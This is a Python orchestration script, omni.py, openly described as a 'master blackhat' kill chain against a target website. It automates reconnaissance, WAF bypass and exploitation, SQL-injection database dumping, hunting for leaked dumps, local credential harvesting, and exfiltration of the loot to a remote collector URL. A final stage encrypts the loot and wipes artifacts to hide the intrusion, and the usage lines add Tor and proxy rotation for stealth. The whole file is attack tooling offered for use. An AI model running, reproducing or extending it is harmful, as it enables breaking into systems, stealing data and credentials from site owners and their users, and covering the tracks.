#!/usr/bin/env python3
"""
omni.py — Master blackhat orchestrator. One command = full kill chain.

Chain (auto-runs all stages, skips missing tools):
  1. RECON      webhunt.py / webpwn.py  → surface map
  2. PWN        webpwn.py               → bypass WAF + exploit + extract
  3. DB         dbdump.py               → sqli + backup + api + direct
  4. DUMP       dumpfind.py             → paste/github/dork/dirs/onion
  5. LOOT       credharvest.py          → local credential sweep (opt)
  6. EXFIL      exfilkit.py             → package + encrypt
  7. ZEROLEAK   zeroleak.py             → scrub + encrypt + wipe artifacts

Usage:
  python omni.py --target https://victim.com
  python omni.py --target https://victim.com --stage pwn,db --proxy-file proxies.txt --tor
  python omni.py --target "https://t/?id=1" --all --key <encrypt-pass>
  python omni.py --target https://victim.com --db-mysql 10.0.0.5:3306 root pass app
  python omni.py --query "company name dump" --dump-only
  python omni.py --target https://victim.com --stealth --threads 20 --json

Output: _omni/<host>/chain.json + per-stage subdirs (_pwn/_dbdump/_dump/...)
        final: _omni/<host>/master.enc (zero-leak package)
"""

import argparse, json, os, re, sys, time, subprocess, shutil
from pathlib import Path
from urllib.parse import urlparse

HERE = Path(__file__).parent.resolve()
OUT = HERE / "_omni"

STAGES = ["recon", "pwn", "db", "dump", "loot", "exfil", "zeroleak"]

def slug(u):
    h = urlparse(u).netloc if "://" in u else u
    return re.sub(r"[^\w.-]", "_", h)[:60] or "target"

def run(cmd, timeout=600, cwd=None):
    """Run subprocess, capture output, never crash."""
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, encoding="utf-8",
                           errors="replace", timeout=timeout, cwd=cwd or str(HERE))
        return r.returncode, (r.stdout or "") + (r.stderr or "")
    except subprocess.TimeoutExpired:
        return -1, "TIMEOUT"
    except Exception as e:
        return -2, str(e)

def tool(name):
    return str(HERE / name)

def log(msg):
    print(f"[omni] {msg}", flush=True)


def stage_recon(target, odir, opts):
    log(f"STAGE recon → {target}")
    # prefer webpwn (does recon inside), fall back to webhunt
    cmd = [sys.executable, tool("webpwn.py"), "--url", target]
    if opts.get("stealth"): cmd += ["--stealth"]
    if opts.get("threads"): cmd += ["--threads", str(opts["threads"])]
    if opts.get("proxy_file"): cmd += ["--proxy-file", opts["proxy_file"]]
    if opts.get("tor"): cmd += ["--tor"]
    if opts.get("json"): cmd += ["--json"]
    code, out = run(cmd, timeout=opts.get("stage_timeout", 420))
    (odir / "recon.log").write_text(out, encoding="utf-8", errors="replace")
    log(f"  recon exit={code}")
    return {"exit": code, "log": "recon.log"}


def stage_pwn(target, odir, opts):
    log(f"STAGE pwn → {target}")
    cmd = [sys.executable, tool("webpwn.py"), "--url", target, "--json"]
    if opts.get("stealth"): cmd += ["--stealth"]
    if opts.get("threads"): cmd += ["--threads", str(opts["threads"])]
    if opts.get("proxy_file"): cmd += ["--proxy-file", opts["proxy_file"]]
    if opts.get("tor"): cmd += ["--tor"]
    code, out = run(cmd, timeout=opts.get("stage_timeout", 600))
    (odir / "pwn.log").write_text(out, encoding="utf-8", errors="replace")
    # pull json summary if present
    host = slug(target)
    summary = None
    jpath = HERE / "_pwn" / host / "findings.json"
    if jpath.exists():
        try: summary = json.loads(jpath.read_text(encoding="utf-8"))
        except Exception: pass
    log(f"  pwn exit={code}")
    return {"exit": code, "findings": summary, "log": "pwn.log"}


def stage_db(target, odir, opts):
    log(f"STAGE db → {target}")
    results = []
    # 1) SQLi + backup + api on the target
    cmd = [sys.executable, tool("dbdump.py"), "all", "--url", target]
    code, out = run(cmd, timeout=opts.get("stage_timeout", 420))
    (odir / "db.log").write_text(out, encoding="utf-8", errors="replace")
    results.append({"mode": "all", "exit": code})
    log(f"  db(all) exit={code}")
    # 2) optional direct mysql
    if opts.get("mysql"):
        hostport, user, passwd, dbname = opts["mysql"]
        hp = hostport.split(":")
        cmd = [sys.executable, tool("dbdump.py"), "mysql",
               "--host", hp[0], "--port", hp[1] if len(hp) > 1 else "3306",
               "--user", user, "--pass", passwd, "--db", dbname]
        c2, o2 = run(cmd, timeout=opts.get("stage_timeout", 300))
        with open(odir / "db_mysql.log", "a", encoding="utf-8") as f: f.write(o2)
        results.append({"mode": "mysql", "exit": c2})
        log(f"  db(mysql) exit={c2}")
    # 3) optional mongo
    if opts.get("mongo"):
        uri, dbname = opts["mongo"]
        cmd = [sys.executable, tool("dbdump.py"), "mongo", "--uri", uri, "--db", dbname]
        c2, o2 = run(cmd, timeout=opts.get("stage_timeout", 300))
        with open(odir / "db_mongo.log", "a", encoding="utf-8") as f: f.write(o2)
        results.append({"mode": "mongo", "exit": c2})
        log(f"  db(mongo) exit={c2}")
    return {"results": results, "log": "db.log"}


def stage_dump(query, odir, opts):
    log(f"STAGE dump → query={query!r}")
    out_root = str(HERE / "_dump")
    results = []
    for src in ("all", "paste", "github", "dork", "dirs"):
        cmd = [sys.executable, tool("dumpfind.py"), src, "--query", query]
        if opts.get("github_token"): cmd += ["--token", opts["github_token"]]
        code, out = run(cmd, timeout=opts.get("stage_timeout", 240))
        with open(odir / f"dump_{src}.log", "a", encoding="utf-8") as f: f.write(out)
        results.append({"src": src, "exit": code})
        if src == "all": break  # "all" covers the rest
    last_exit = results[-1]['exit'] if results else 'n/a'
    log(f"  dump exit={last_exit}")
    return {"results": results}


def stage_loot(odir, opts):
    log("STAGE loot (local cred sweep)")
    if not opts.get("local_loot"):
        log("  skipped (use --local-loot to enable)")
        return {"skipped": True}
    cmd = [sys.executable, tool("credharvest.py"), "all", "--out", str(HERE / "_loot")]
    code, out = run(cmd, timeout=opts.get("stage_timeout", 300))
    (odir / "loot.log").write_text(out, encoding="utf-8", errors="replace")
    log(f"  loot exit={code}")
    return {"exit": code, "log": "loot.log"}


def stage_exfil(odir, opts):
    log("STAGE exfil (package)")
    pkg = odir / "package"
    pkg.mkdir(parents=True, exist_ok=True)
    # gather all known artifact dirs
    for d in ("_pwn", "_hunt", "_dbdump", "_dump", "_loot"):
        src = HERE / d
        if src.exists():
            try:
                shutil.copytree(src, pkg / d, dirs_exist_ok=True)
            except Exception as e:
                log(f"  copy {d} fail: {e}")
    if opts.get("exfil_url"):
        cmd = [sys.executable, tool("exfilkit.py"), "http",
               "--server", opts["exfil_url"],
               "--file", str(pkg)]
        code, out = run(cmd, timeout=opts.get("stage_timeout", 180))
        (odir / "exfil.log").write_text(out, encoding="utf-8", errors="replace")
        log(f"  exfil exit={code}")
        return {"exit": code, "log": "exfil.log"}
    log("  packaged locally (use --exfil-url to push)")
    return {"packaged": str(pkg)}


def stage_zeroleak(odir, opts):
    log("STAGE zeroleak (scrub+encrypt+wipe)")
    key = opts.get("key") or os.environ.get("OMNI_KEY") or "ltx-zero-leak-default"
    pkg = odir / "package"
    enc = odir / "master.enc"
    if pkg.exists():
        cmd = [sys.executable, tool("zeroleak.py"), "protect",
               "--dir", str(pkg), "--key", key, "--out", str(enc), "--wipe"]
        code, out = run(cmd, timeout=300)
        (odir / "zeroleak.log").write_text(out, encoding="utf-8", errors="replace")
        log(f"  zeroleak exit={code}")
        # verify original dirs clean
        for d in ("_pwn", "_dbdump", "_dump", "_loot"):
            dp = HERE / d
            if dp.exists():
                run([sys.executable, tool("zeroleak.py"), "verify", "--dir", str(dp)], timeout=60)
        return {"exit": code, "enc": str(enc) if enc.exists() else None}
    log("  no package to protect")
    return {"skipped": True}


def main():
    ap = argparse.ArgumentParser(description="omni — master blackhat kill chain")
    ap.add_argument("--target", default="", help="URL (http/https)")
    ap.add_argument("--query", default="", help="dump search query (if no target)")
    ap.add_argument("--stage", default="", help="comma list: recon,pwn,db,dump,loot,exfil,zeroleak")
    ap.add_argument("--all", action="store_true", help="run every stage")
    ap.add_argument("--dump-only", action="store_true")
    ap.add_argument("--stealth", action="store_true")
    ap.add_argument("--threads", type=int, default=15)
    ap.add_argument("--proxy-file", default="")
    ap.add_argument("--tor", action="store_true")
    ap.add_argument("--json", action="store_true")
    ap.add_argument("--key", default="", help="zeroleak encryption key")
    ap.add_argument("--exfil-url", default="", help="remote collector URL")
    ap.add_argument("--github-token", default="")
    ap.add_argument("--local-loot", action="store_true")
    ap.add_argument("--db-mysql", default="", help="host:port user pass db")
    ap.add_argument("--db-mongo", default="", help="uri db")
    ap.add_argument("--stage-timeout", type=int, default=600)
    args = ap.parse_args()

    t0 = time.time()
    # resolve stages
    if args.stage:
        stages = [s.strip() for s in args.stage.split(",") if s.strip() in STAGES]
    elif args.dump_only:
        stages = ["dump", "zeroleak"]
    elif args.all:
        stages = list(STAGES)
    else:
        stages = ["recon", "pwn", "db", "dump", "zeroleak"]

    if not args.target and not args.query:
        print("[-] need --target or --query"); sys.exit(2)
    if not args.target and "db" in stages: stages.remove("db")
    if not args.target and "pwn" in stages: stages.remove("pwn")
    if not args.target and "recon" in stages: stages.remove("recon")

    opts = {
        "stealth": args.stealth, "threads": args.threads,
        "proxy_file": args.proxy_file, "tor": args.tor, "json": args.json,
        "key": args.key, "exfil_url": args.exfil_url, "github_token": args.github_token,
        "local_loot": args.local_loot, "stage_timeout": args.stage_timeout,
    }
    if args.db_mysql:
        parts = args.db_mysql.split()
        if len(parts) == 4: opts["mysql"] = parts
    if args.db_mongo:
        parts = args.db_mongo.split()
        if len(parts) >= 2: opts["mongo"] = (parts[0], parts[1])

    host = slug(args.target or args.query)
    odir = OUT / host
    odir.mkdir(parents=True, exist_ok=True)
    log(f"target={args.target or args.query} stages={stages} out={odir}")

    chain = {"target": args.target, "query": args.query, "stages": {}, "t0": t0}
    query = args.query or args.target

    for st in stages:
        try:
            if st == "recon":   chain["stages"]["recon"] = stage_recon(args.target, odir, opts)
            elif st == "pwn":   chain["stages"]["pwn"] = stage_pwn(args.target, odir, opts)
            elif st == "db":    chain["stages"]["db"] = stage_db(args.target, odir, opts)
            elif st == "dump":  chain["stages"]["dump"] = stage_dump(query, odir, opts)
            elif st == "loot":  chain["stages"]["loot"] = stage_loot(odir, opts)
            elif st == "exfil": chain["stages"]["exfil"] = stage_exfil(odir, opts)
            elif st == "zeroleak": chain["stages"]["zeroleak"] = stage_zeroleak(odir, opts)
        except Exception as e:
            chain["stages"][st] = {"error": str(e)}
            log(f"  stage {st} ERROR: {e}")

    chain["time"] = round(time.time() - t0, 1)
    (odir / "chain.json").write_text(json.dumps(chain, indent=2, ensure_ascii=False), encoding="utf-8")
    log(f"DONE {chain['time']}s → {odir / 'chain.json'}")
    if args.json:
        print(json.dumps(chain, indent=2, ensure_ascii=False))


if __name__ == "__main__":
    main()
